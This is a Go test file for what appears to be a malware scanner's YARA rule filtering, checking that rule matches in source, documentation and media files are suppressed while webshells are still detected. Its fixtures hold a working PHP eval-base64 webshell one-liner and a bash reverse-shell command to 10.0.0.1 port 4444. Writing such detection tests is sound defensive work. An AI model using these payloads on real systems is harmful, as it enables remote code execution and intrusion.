// QuanticoBit.com — feito por Rodolfo Brandão (RodolfoBrandaoOficial)
package core

import "testing"

func TestYaraAllowedFalsePositives(t *testing.T) {
	user := &YRule{Name: "PoetRat_Python", Source: "community.yar", Severity: SevMalware}
	own := &YRule{Name: "QB_Bash_Reverse_Shell", Source: "builtin", Severity: SevMalware}
	weak := &YRule{Name: "is__osx", Source: "community.yar", Severity: SevMalware}
	cases := []struct {
		r    *YRule
		path string
		ok   bool
		sev  Severity
	}{
		{own, "/x/internal/core/core_test.go", false, SevMalware}, // código-fonte
		{own, "/x/rules/builtin.yar", false, SevMalware},          // as próprias regras
		{own, "/x/README.md", false, SevMalware},                  // documentação
		{weak, "/tmp/a.bin2", false, SevMalware},                  // regra de tipo de arquivo
		{user, "/tmp/video.mov", false, SevMalware},               // mídia + regra da comunidade
		{own, "/tmp/foto.jpg", true, SevMalware},                  // regra própria em imagem (webshell escondida) continua
		{own, "/tmp/webshell.php", true, SevMalware},              // caso real
		{user, "/tmp/x.php", true, SevMalware},                    // caso real
		{own, "/tmp/QuanticoShield.dmg", true, SevSuspicious},     // instalador: só suspeito
	}
	for _, c := range cases {
		sev, ok := yaraAllowed(c.r, c.path, c.r.Severity)
		if ok != c.ok || (ok && sev != c.sev) {
			t.Errorf("%s/%s: ok=%v sev=%v, esperado ok=%v sev=%v", c.r.Name, c.path, ok, sev, c.ok, c.sev)
		}
	}
}

func TestSourceWithMalwareStringsNotFlagged(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	p := write(t, d, "core_test.go", []byte("package x\nvar s = `<?php @eval(base64_decode($_POST['x'])); ?>`\nvar b = \"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\"\n"))
	if dets, _, _ := e.ScanFile(p); len(dets) != 0 {
		t.Errorf("código-fonte com exemplos gerou alarme: %v", dets)
	}
	// o mesmo conteúdo como .php continua detectado
	p2 := write(t, d, "a.php", []byte(`<?php @eval(base64_decode($_POST['x'])); ?>`))
	if dets, _, _ := e.ScanFile(p2); len(dets) == 0 {
		t.Error("webshell .php deixou de ser detectada")
	}
}
